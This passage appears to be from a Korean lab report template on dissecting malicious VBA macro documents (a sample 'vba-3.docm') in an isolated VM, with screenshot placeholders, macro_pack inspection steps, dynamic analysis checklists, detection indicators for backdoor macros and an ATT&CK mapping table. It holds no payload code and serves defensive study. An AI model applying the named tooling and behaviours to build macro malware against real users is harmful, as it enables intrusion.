**\[SCREENSHOT-09\] 모의 다운로드 트래픽 또는 프록시 로그**

**\[SCREENSHOT-10\] 파일 생성 이벤트 및 저장 경로**

### 5.3 기록 표

| 관찰 항목 | 결과 |
| --- | --- |
| 참조 URL / 도메인 | \[값 또는 미확인\] |
| 연결 대상 IP | \[값 또는 미확인\] |
| 생성 파일 경로 | \[경로 또는 미확인\] |
| 생성 파일 해시 | \[SHA-256\] |
| 파일 실행 시도 | \[관찰 / 미관찰 / 차단\] |
| 근거 로그 | \[로그 파일명 / 이벤트 ID\] |

## 6. macro\_pack을 이용한 문서 구조 확인

### 6.1 도구 개요

macro\_pack은 Office 문서 내 매크로를 다루는 도구다. 본 실습에서는 격리 환경에서 생성된 샘플을 대상으로 문서 컨테이너 구조, VBA 스트림, 자동 실행 이벤트 및 난독화 흔적을 확인한다.

### 6.2 확인 항목

- 도구 버전 및 실행 환경
- 입력 문서와 출력 문서의 파일명 및 해시
- 문서에 포함된 VBA 프로젝트 존재 여부
- 자동 실행 이벤트 및 주요 함수
- 난독화·문자열 인코딩 흔적
- Word에서 열었을 때 표시되는 보안 경고

**\[SCREENSHOT-11\] macro\_pack 버전 및 도움말**

**\[SCREENSHOT-12\] 실습 문서 생성 또는 검사 결과**

**\[SCREENSHOT-13\] 생성 문서의 VBA 프로젝트 확인**

## 7. `vba-3.docm` 샘플 실행 전후 분석

### 7.1 실행 전 검사

- 원본 파일 보존 및 SHA-256 계산
- 확장자와 실제 파일 형식 일치 여부
- ZIP 컨테이너 내부 구성 확인
- VBA 프로젝트 및 매크로 스트림 존재 여부
- 문자열, URL, 명령 실행 관련 참조 확인
- 백신 검사 결과 기록

**\[SCREENSHOT-14\] vba-3.docm 파일 속성 및 해시**

**\[SCREENSHOT-15\] 문서 내부 구성 또는 VBA 추출 결과**

### 7.2 동적 분석

- 스냅샷 복원 후 네트워크 격리 상태 확인
- 실행 전 Process Monitor 캡처 시작
- 문서 열기 및 매크로 실행 여부 확인
- 프로세스 생성, 파일 쓰기, 레지스트리 접근 관찰
- 네트워크 연결 시도 기록
- 분석 종료 후 VM 스냅샷 복원

**\[SCREENSHOT-16\] 문서 실행 직후 프로세스 트리**

**\[SCREENSHOT-17\] Process Monitor 이벤트 필터 및 결과**

**\[SCREENSHOT-18\] 네트워크 연결 관찰 결과**

### 7.3 행위 타임라인

| 순서 | 시각 | 행위 | 근거 |
| --- | --- | --- | --- |
| 1 | \[시각\] | 문서 열기 | \[로그/화면\] |
| 2 | \[시각\] | 매크로 이벤트 진입 여부 | \[로그/화면\] |
| 3 | \[시각\] | 자식 프로세스 생성 여부 | \[로그/화면\] |
| 4 | \[시각\] | 파일 또는 레지스트리 접근 | \[로그/화면\] |
| 5 | \[시각\] | 네트워크 연결 시도 여부 | \[로그/화면\] |

## 8. VBA 기반 백도어 문서의 행위 모델과 탐지

### 8.1 분석 범위

실제 백도어 페이로드를 제작하거나 원격 제어 기능을 활성화하지 않는다. 대신 매크로 문서가 초기 실행 지점으로 악용될 때 관찰할 수 있는 행위와 방어 측 탐지 지표를 정리한다.

### 8.2 중점 탐지 지표

- Office 프로세스(예: WINWORD.EXE)에서 비정상 자식 프로세스가 생성되는지
- 스크립트 인터프리터 또는 시스템 유틸리티 실행 여부
- 사용자 임시 디렉터리 등에 비정상 파일이 생성되는지
- 외부 IP·도메인으로의 비정상 연결 시도
- 자동 실행 이벤트 및 난독화된 VBA 문자열
- 예약 작업·Run 키 등 지속성 관련 변경 시도 (실습에서는 변경을 수행하지 않고 읽기 전용으로 확인)

**\[SCREENSHOT-19\] Office 프로세스의 자식 프로세스 관찰**

**\[SCREENSHOT-20\] 파일·레지스트리·네트워크 탐지 로그**

### 8.3 MITRE ATT&CK 매핑 (검증 후 기입)

| 관찰된 행위 | ATT&CK 기법 | 근거 |
| --- | --- | --- |
| 악성 파일을 통한 사용자 실행 유도 | \[기법 ID 확인\] | \[근거\] |
| VBA 또는 스크립트 인터프리터 실행 | \[기법 ID 확인\] | \[근거\] |
| 외부 리소스 접근 시도 | \[기법 ID 확인\] | \[근거\] |
| 후속 페이로드 실행 시도 | \[기법 ID 확인\] | \[근거\] |

※ 실제 관찰한 행위에 한해 매핑하며, 추정만으로 기법을 확정하지 않는다.

## 9. 분석 소견

이번 실습에서는 VBA 매크로가 문서 실행 과정에 개입하고, 메모리 적재에 사용되는 API와 후속 파일 접근 흐름을 확인했다. 그림판 실행은 매크로 동작을 확인하는 단서였지만, 그것만으로 외부 연결이나 후속 파일 실행까지 성공했다고 볼 수는 없다. 실제 분석에서는 Office 프로세스의 자식 프로세스와 파일·네트워크 로그를 함께 대조해야 한다.

## 10. 참고 자료

- Microsoft Office VBA 문서: [https://learn.microsoft.com/office/vba/api/overview/](https://learn.microsoft.com/office/vba/api/overview/)
- Microsoft Office 매크로 보안: [https://learn.microsoft.com/deployoffice/security/internet-macros-blocked](https://learn.microsoft.com/deployoffice/security/internet-macros-blocked)
- MITRE ATT&CK: [https://attack.mitre.org/](https://attack.mitre.org/)
- macro\_pack 프로젝트 문서: [https://github.com/sevagas/macro\_pack](https://github.com/sevagas/macro_pack)
- Metasploit Framework 문서: [https://docs.metasploit.com/](https://docs.metasploit.com/)
